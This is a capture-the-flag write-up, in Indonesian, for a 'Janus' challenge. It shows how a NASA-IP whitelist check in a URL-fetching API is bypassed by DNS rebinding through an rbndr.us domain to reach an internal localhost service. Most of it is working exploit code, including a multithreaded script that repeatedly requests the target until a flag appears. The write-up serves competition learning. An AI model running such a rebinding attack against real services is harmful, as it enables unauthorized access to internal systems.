# Writeup – Janus Challenge (DNS Rebinding Exploit)

## 1. Analisis Awal
Dari kode `main.py` terlihat logika berikut:

- Endpoint `/api` menerima parameter `url`.
- Hostname di-resolve menggunakan `socket.gethostbyname`.
- Hasil IP harus cocok dengan daftar `NASA_IPS` (termasuk hardcoded: `3.175.115.68`, `3.175.115.60`, `3.175.115.113`, `3.175.115.52`).
- Jika valid, server akan `requests.get(target_url)` dan mengalirkan hasilnya kembali ke user.

```python
resolved_ip = socket.gethostbyname(hostname)
if resolved_ip not in NASA_IPS:
    abort(403, "URL does not resolve to NASA")

r = requests.get(target_url, stream=True, timeout=5)
```

## 2. Eksperimen Awal – Single Thread

Coba brute force dengan loop sederhana:
```python
import requests, time

TARGET = "https://janus.secso.cc/api"
REBDOM = "03af7344.7f000001.rbndr.us:5001"

for i in range(1,201):
    try:
        url = f"{TARGET}?url=http://{REBDOM}"
        r = requests.get(url, timeout=10)
        print(i, r.status_code)
        text = r.text.lower()
        if r.status_code == 200 and ("flag" in text or "the flag" in text):
            print("FOUND", i, r.text)
            break
    except Exception as e:
        print(i, "ERR", e)
    time.sleep(0.4)
```

Hasilnya : 
- `403 Forbidden` → saat resolve ke IP non-whitelist.
- `502` → saat resolve ke `127.0.0.1` tapi gagal koneksi.
- Belum berhasil dapat flag.

## 3. Verifikasi DNS Rebinding

Gunakan rbndr.us untuk buat REBDOM:

- Pada field A isi dengan 3.175.115.68 (IP NASA whitelist).
- Pada field B isi dengan 127.0.0.1.

Cek flip di dalam container target:

```python
import socket, time
host = "03af7344.7f000001.rbndr.us"
for i in range(1,21):
    print(i, socket.gethostbyname_ex(host))
    time.sleep(0.4)
```
Output bergantian `['3.175.115.68']` dan `['127.0.0.1']` :

![alt text](image.png)

Jika muncul output seperti di atas Menanadakan bahwa DNS rebinding berfungsi.

## 4. Eksploitasi Multithread
dikarnakan Timing rebind sulit diprediksi pada remote server https://janus.secso.cc/, jadi perlu multithread dengan jitter.
Script:

```python
# janus.py
# Requires: pip install requests
import threading
import requests
import time
import random
import socket
import re
import sys

# ===== CONFIG =====
TARGET_API = "https://janus.secso.cc/api"      # public target API (change if needed)
REBDOM = "03af7344.7f000001.rbndr.us"          # rebinder domain (no port)
REBDOM_PORT = 5001                             # internal app port on target
REBDOM_FULL = f"{REBDOM}:{REBDOM_PORT}"
# IP you used as A when generating the rebinder; set to the IP accepted by main.py
# If main.py has a hardcoded union of IPs, use one from that union (e.g. '3.175.115.68')
A_IP_EXPECTED = "3.175.115.68"

THREADS = 18
ATTEMPTS_PER_THREAD = 2000
REQUEST_TIMEOUT = 12   # seconds
MIN_SLEEP = 0.08
MAX_SLEEP = 0.30

# DNS check parameters
DNS_CHECK_TRIES = 30
DNS_CHECK_INTERVAL = 0.35

# Regex to identify flag format K17{...}
FLAG_RE = re.compile(r"K17\{[^}]+\}")

URL = f"{TARGET_API}?url=http://{REBDOM_FULL}"

stop_event = threading.Event()
found_lock = threading.Lock()
found_flag = None

def check_rebdomain_flip(host, tries=DNS_CHECK_TRIES, interval=DNS_CHECK_INTERVAL):
    """Quick check to ensure the rebinder domain resolves sometimes to A_IP_EXPECTED and sometimes to 127.0.0.1."""
    seen_a = False
    seen_b = False
    print(f"[+] Checking REBDOM flip for {host} (need to observe both A and B)...")
    for i in range(1, tries+1):
        try:
            _, _, addrs = socket.gethostbyname_ex(host)
            addr = addrs[0] if addrs else "<none>"
        except Exception as e:
            addr = f"ERR:{e}"
        print(f"  dns {i:02d}: {addr}")
        if addr == "127.0.0.1":
            seen_b = True
        if addr == A_IP_EXPECTED:
            seen_a = True
        # if both seen, return True
        if seen_a and seen_b:
            print("[+] Flip observed (both A and B). Good to proceed.")
            return True
        time.sleep(interval)
    print("[!] Flip check ended. Observed A:", seen_a, " B:", seen_b)
    return seen_a and seen_b

def worker(tid):
    """Thread worker: repeatedly request the TARGET API until flag found or attempts exhausted."""
    global found_flag
    session = requests.Session()
    for i in range(1, ATTEMPTS_PER_THREAD + 1):
        if stop_event.is_set():
            return
        try:
            r = session.get(URL, timeout=REQUEST_TIMEOUT)
            status = r.status_code
            txt = r.text or ""
            print(f"[T{tid:02d}] {i:04d} -> {status}")
            if status == 200:
                m = FLAG_RE.search(txt)
                if m:
                    with found_lock:
                        found_flag = m.group(0)
                    print("\n=== FLAG FOUND ===")
                    print(found_flag)
                    stop_event.set()
                    return
        except requests.exceptions.SSLError:
            print(f"[T{tid:02d}] SSL_ERR")
        except Exception as e:
            print(f"[T{tid:02d}] ERR {type(e).__name__}: {e}")
        time.sleep(random.uniform(MIN_SLEEP, MAX_SLEEP))

def main():
    print("=== Multithread DNS-rebind flag finder ===")
    print("Target API:", TARGET_API)
    print("REBDOM full:", REBDOM_FULL)
    print("A_IP_EXPECTED:", A_IP_EXPECTED)
    print()

    # quick check: observe A and B at least once
    flip_ok = check_rebdomain_flip(REBDOM)
    if not flip_ok:
        print("\n[!] WARNING: REBDOM did not reliably flip during quick check.")
        print("    You can still try, but chances are lower. Verify you used the correct A IP and that the rebinder works from target.")
        # continue anyway (user may still want to try)
    else:
        print("[+] Proceeding to threaded attempts...")

    # start worker threads
    threads = []
    print(f"[+] Starting {THREADS} threads (each will attempt up to {ATTEMPTS_PER_THREAD} requests).")
    for t in range(THREADS):
        th = threading.Thread(target=worker, args=(t+1,), daemon=True)
        th.start()
        threads.append(th)
        # small stagger to avoid perfect sync
        time.sleep(0.02)

    try:
        # wait until found or threads are done
        while not stop_event.is_set() and any(th.is_alive() for th in threads):
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("[*] Interrupted by user; stopping.")
        stop_event.set()

    if found_flag:
        print("\n[+] Completed — flag captured:")
        print(found_flag)
    else:
        print("\n[!] Completed without finding flag.")
        print("Tips: try different A_IP_EXPECTED (choose one IP from target's 'images-api.nasa.gov' view),")
        print("increase ATTEMPTS_PER_THREAD or THREADS, adjust MIN_SLEEP/MAX_SLEEP jitter, or regenerate rebinder with different A.")

if __name__ == "__main__":
    main()
```

Flag:

![alt text](image-1.png)